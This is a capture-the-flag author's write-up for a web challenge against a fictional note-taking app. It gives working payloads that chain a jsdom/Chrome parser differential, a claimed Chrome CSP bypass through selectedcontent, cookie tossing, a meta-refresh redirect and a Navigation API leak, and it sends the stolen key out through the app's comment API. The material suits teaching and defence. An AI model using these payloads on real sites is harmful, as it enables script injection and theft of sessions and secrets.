## OMT

**Category:** web / client-side  
**Flag:** `nite{w41t_l3t5_d0_1t_0n3_m0r3_t1m3}`  
**Solves:** 31

> *Added mid-CTF in the third wave, after too many OLT solves. First time I've made a challenge that relies on a customizable-select browser bug I'd read about and thought "someone should build a CTF challenge around that."*

Palimpsest is an archival note-taking app. Notes are written in HTML, validated against an allowlist, and stored exactly as submitted. Finished notes can be sent to an archivist at the archive desk, who reviews them from an isolated `render.palimpsest.test` subdomain.

## TL;DR

1. **Parser differential.** jsdom "in select" insertion mode silently drops tags outside its allowlist. Chrome 135+ keeps them via customizable select. `<select><style><option title="</style><script>X</script>">` -- jsdom sees an attribute value; Chrome runs the script.
2. **CSP bypass via selectedcontent (crbug 585891788).** The bot pins Chrome 160.0.8166.0, which is vulnerable. The `<selectedcontent>` live update detaches the script mid-parse; `</b>` re-inserts it without the parser-inserted flag. `'strict-dynamic'` trusts it.
3. **Cookie tossing from the render frame.** `render.palimpsest.test` is same-site with `palimpsest.test`. Plant our session cookie scoped to `path=/notes` and `postMessage` the desk to open note A under our session.
4. **Meta refresh bridge.** Note A renders via `innerHTML` -- scripts don't fire. A `<meta http-equiv=refresh>` sends the desk window to note B's `/print` path, where the bypass fires on the app origin.
5. **Navigation API traversal.** `NavigationHistoryEntry.url` is null under `no-referrer` policy, but `e.destination.url` in a `navigate` event exposes the full URL. The shift code lives at entry 1 (the login redirect). `traverseTo` fires the event; a `keepalive` fetch to `/api/desk/escrow` completes before the page unloads.
6. **Exfil via comments.** The escrow key is posted as a comment on a drop note. The attacker reads it with their own session.

---

## recon

| service | internal name | notes |
|---|---|---|
| app | `palimpsest.test` | Express, two hostnames same container |
| render | `render.palimpsest.test` | note preview, no session, same container |
| bot | internal | Chrome for Testing 160.0.8166.0, V8 jitless, no popups, 10 s review |

Things that shape the attack:

- **Two hostnames, one container:** `palimpsest.test` and `render.palimpsest.test` are aliased to the same service. Same-site cookies flow freely between them.
- **Bot network:** `--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE palimpsest.test, EXCLUDE render.palimpsest.test`. No external internet. Anything we leak must come back through the app.
- **Flag at `/api/desk/escrow`:** requires archivist session cookie + `x-csrf-token` header + `x-desk-shift` header simultaneously. Headers mean the call must come from JS on `palimpsest.test`.
- **Shift code:** generated once per hour, delivered to the archivist at login via redirect `GET /desk?shift=<code>`. That URL is entry 1 in the tab's history. The code never appears in any page body.
- **Note validator:** parses with jsdom (parse5), walks the DOM, rejects any element not on the allowlist. Accepts or rejects, never rewrites -- stores exactly what was submitted.
- **CSP:** `script-src 'nonce-RANDOM' 'strict-dynamic'` -- fresh nonce per response.
- **Comment system:** archivist can post comments on submitted notes. Attacker reads them via `/api/notes/<id>/comments`.
- **Note render paths:**

| path | how the body is rendered |
|---|---|
| `render.palimpsest.test/v/<token>` | streamed through the HTML parser |
| `/notes/<id>/print` | streamed through the HTML parser |
| `/notes/<id>` (owner view) | `innerHTML = body` via JS |

---

## reading the source

The bot pins a specific Chrome for Testing build. When an author does that it is worth paying attention to.

```dockerfile
ARG CHROME_VERSION=160.0.8166.0
```

The bot runs `--js-flags=--jitless,--noexpose_wasm`. No popups. The bot logs in as archivist, visits `GET /desk/<sid>`, and waits 10 seconds.

The flag endpoint:

```js
app.get('/api/desk/escrow', asyncRoute(async (req, res) => {
  if (!req.user || req.user.role !== 'archivist') return res.status(404).json({ error: 'not_found' });
  if (!tokensMatch(req.get('x-csrf-token'), req.session.csrf)) return res.status(403).json({ error: 'invalid_csrf' });
  if (!tokensMatch(req.get('x-desk-shift'), req.session.shift)) return res.status(403).json({ error: 'shift_required' });
  res.json({ key: ESCROW_KEY });
}));
```

Three things simultaneously: archivist session, correct CSRF header, correct shift header.

The shift code lives only at the login redirect:

```js
// on archivist login:
res.redirect(`/desk?shift=${shift.code}`);
```

That redirect URL is entry 1 in the archivist's tab history. It never appears in any page body.

The note validator:

```js
const ELEMENTS = {
  p: [], br: [], hr: [], span: [], div: [],
  h1: [], h2: [], h3: [], h4: [],
  b: [], i: [], u: [], s: [], em: [], strong: [], small: [], sub: [], sup: [], mark: [], code: [], kbd: [], abbr: [],
  pre: [], blockquote: ['cite'],
  ul: [], ol: ['start', 'reversed'], li: ['value'],
  dl: [], dt: [], dd: [],
  a: ['href'],
  table: [], caption: [], thead: [], tbody: [], tfoot: [], tr: [], td: ['colspan', 'rowspan'], th: ['colspan', 'rowspan', 'scope'],
  details: ['open'], summary: [],
  figure: [], figcaption: [],
  label: [], input: ['type', 'checked', 'disabled'],
  select: ['name', 'disabled', 'multiple'], option: ['value', 'selected', 'disabled', 'label'], optgroup: ['label', 'disabled'],
};
```

`script`, `style`, `meta`, `template`, `button`, `selectedcontent` -- all absent. `select`, `option`, `optgroup` -- present.

---

## parser differential

jsdom (parse5) uses the HTML5 "in select" insertion mode and silently drops any start tag that isn't `option`, `optgroup`, `hr`, `select`, `input`, `keygen`, `textarea`, `script`, or `template`. Chrome 135+ keeps those elements because of the customizable select feature and processes them normally.

```
<select><style><option title="</style><script>X</script>">
```

| parser | result |
|---|---|
| parse5 (jsdom) | `select > option[title="</style><script>X</script>"]` -- attribute value, no forbidden tags, accepted |
| Chrome 160.0.8166.0 | `select > style`, then a real `<script>X</script>` |

jsdom sees the script as attribute text and accepts the note. Chrome runs it.

---

## getting past the nonce

Scripts streamed through the main HTML parser are parser-inserted and need a matching nonce. `'strict-dynamic'` with a fresh random nonce per response means no inline payload works directly.

The bot runs Chrome for Testing 160.0.8166.0. Searching the Chromium history from that build forward for `selectedcontent` and CSP turns up [crbug 585891788](https://issues.chromium.org/issues/585891788), fixed in 160.0.8176.0.

How it works: while the parser builds the selected option, the `<selectedcontent>` live update detaches the script it is currently working on. A stray `</b>` runs the adoption agency algorithm, which re-inserts the script without its parser-inserted flag. `'strict-dynamic'` sees an uninserted script and trusts it.

Wrapping the bypass around the parser differential:

```html
<select><button><selectedcontent><b><option selected><div>
<style><option title="</style>
<script>JS</script>
</b></div></option></selectedcontent></button></select>EXTRA">
```

jsdom drops `<button>`, `<selectedcontent>`, `<b>`, `<div>`, and `<style>` inside `<select>`. It sees `<select><option title="...">` with the rest as an attribute value. The sentinel `<hr data-end>` that the validator appends comes through cleanly, so the note is accepted. Chrome builds the full DOM and the bypass fires.

This only triggers on paths where the note is streamed through the HTML parser -- `/notes/<id>/print` and `render.palimpsest.test/v/<token>`. The owner view uses `innerHTML` and scripts never fire there.

---

## escaping the preview frame

The archivist's desk frames `render.palimpsest.test/v/<token>`, which runs with no session. The app refuses to be framed anywhere else.

The desk listens for messages from the preview frame:

```js
addEventListener('message', e => {
  if (e.origin !== viewer || e.source !== frame.contentWindow) return;
  const msg = e.data || {};
  if (msg.type === 'open' && typeof msg.href === 'string') {
    const url = new URL(msg.href, location.href);
    if (url.origin === location.origin) {
      if (NOTE.test(url.pathname)) location.assign(url.pathname);
    }
  }
});
```

Only paths matching `/notes/<16 hex>` are allowed. That opens the note in the desk window.

`render.palimpsest.test` is same-site with `palimpsest.test`, so a cookie set from the frame with `domain=palimpsest.test` is sent to the app. Setting it on `path=/notes` means it takes priority over the archivist's session on those paths specifically (longer path wins), while `/desk` and `/api` still use the archivist's cookie.

```js
document.cookie = `psid=${ATTACKER_SID}; domain=palimpsest.test; path=/notes`;
parent.postMessage({type: 'open', href: '/notes/<A>'}, '*');
```

The desk opens note A under our session.

---

## navigating without running scripts

Note A's owner view renders the body with `innerHTML`. Scripts never fire that way. But `<meta http-equiv=refresh>` is processed when inserted into the document and CSP has no directive for it.

Hidden inside the same differential wrapper in note A:

```html
...<meta http-equiv=refresh content='0;url=/notes/<B>/print'>">
```

The archivist's window navigates to B's print view, still under the planted cookie. B is streamed through the main parser on the app origin and the bypass fires.

---

## leaking the shift code via Navigation API

The CSRF token is easy: `/desk` is outside `/notes`, so fetching it returns the archivist's real page with their token in `<meta name="csrf-token">`.

The shift code only appeared in the redirect URL at login -- `GET /desk?shift=<code>`. That page is entry 1 in the tab's history.

`navigation.entries()` lists those entries, but `NavigationHistoryEntry.url` is null for any entry whose document had a `no-referrer` referrer policy. The app sends that everywhere.

The URL is still reachable through a traversal:

```js
navigation.addEventListener('navigate', e => {
  if (e.navigationType === 'traverse') {
    const url = e.destination.url; // full URL, not nulled like entries()
    fetch('/api/desk/escrow', {
      headers: {'x-csrf-token': t, 'x-desk-shift': new URL(url).searchParams.get('shift')}
    }).then(r => r.json()).then(j =>
      fetch('/api/notes/<drop>/comments', {
        method: 'POST', keepalive: true,
        headers: {'content-type': 'application/json', 'x-csrf-token': t},
        body: JSON.stringify({text: j.key})
      })
    );
  }
});
navigation.traverseTo(navigation.entries()[1].key);
```

`navigation.traverseTo(key)` fires a `navigate` event before anything unloads, and `destination.url` has the full URL including query string. The traversal is cross-document so `cancelable` is false and the page navigates away anyway. A `fetch` with `keepalive: true` goes out even as the page unloads. The escrow key lands as a comment on the drop note, readable by the attacker via the comments API.

---

## full chain

```
attacker server
  └─ note A (render frame XSS)
       cookie toss psid -> palimpsest.test /notes
       postMessage open /notes/<A>
  └─ note A (desk, innerHTML, our session)
       <meta refresh> -> /notes/<B>/print
  └─ note B (/print, our session, main parser)
       selectedcontent bypass fires
       fetch /desk -> CSRF token
       traverseTo entries()[1] -> navigate event -> destination.url -> shift code
       fetch /api/desk/escrow (keepalive) -> escrow key
       POST /api/notes/<drop>/comments (keepalive)
attacker reads /api/notes/<drop>/comments -> flag
```

---

## things that don't work (on purpose)

- **XSS via innerHTML paths:** owner view and desk use `innerHTML`, so parser-inserted scripts and the selectedcontent bypass both require the `/print` or render paths.
- **Popups:** bot has popup blocking on. No `window.open` channel.
- **External exfil:** bot's DNS resolver blocks everything except `palimpsest.test` and `render.palimpsest.test`. All exfil must go through the comment system.
- **Reading `NavigationHistoryEntry.url` directly:** `no-referrer` policy on every response nulls it. The traversal event's `destination.url` is the only way out.
- **Grabbing the shift code from the page:** it only appears in the login redirect URL and is never written to any page body or response.
- **Skipping cookie tossing:** the render frame runs with no session, and the desk's postMessage handler only allows `/notes/<16hex>` paths, so we can't navigate to `/print` directly from the frame.

---

## unintended solve

The first team to finish the whole event solved OMT in under two minutes.

Looking at the script they left behind, they found two alternative paths to the same primitives.

**`<xmp>` differential.** The intended trigger was `<style>` as a raw-text element inside `<select>`. They used `<xmp>` instead:

```html
<select><xmp><span title="</xmp></select>PAYLOAD"></select>
```

jsdom "in select" mode drops both `<xmp>` and `<span>`. The span tag is processed as one token with name=span and attribute title=`</xmp></select>PAYLOAD`, so the entire payload is absorbed as an attribute value. jsdom walks an empty `<select></select>` and passes the note. Chrome keeps `<xmp>` as a raw-text element. `</xmp>` terminates it. `</select>` ends the select. The parser drops into body context and the payload runs.

**`data:` script src.** Instead of an inline script, they used `<script src='data:text/javascript;base64,...'>`. The selectedcontent CSP bypass fires the same way and `'strict-dynamic'` trusts the re-inserted external script.

Everything else followed the same chain. I thought I had tested for unintended paths but brain fog mid-CTF is real. Most teams who solved it went the intended route.

---

## running the solver

Needs Node 20+, no packages.

```
node solve.js http://<instance>:3000
```

The script registers an attacker account, creates the three notes (render XSS, meta refresh bridge, CSP bypass + Navigation API payload), submits note A for archivist review, then polls the drop note's comments until the escrow key appears.

The shift code rotates hourly. If the bot's review window straddles the rotation, resubmit. The 10-second review window makes mid-rotation collisions very unlikely in practice.
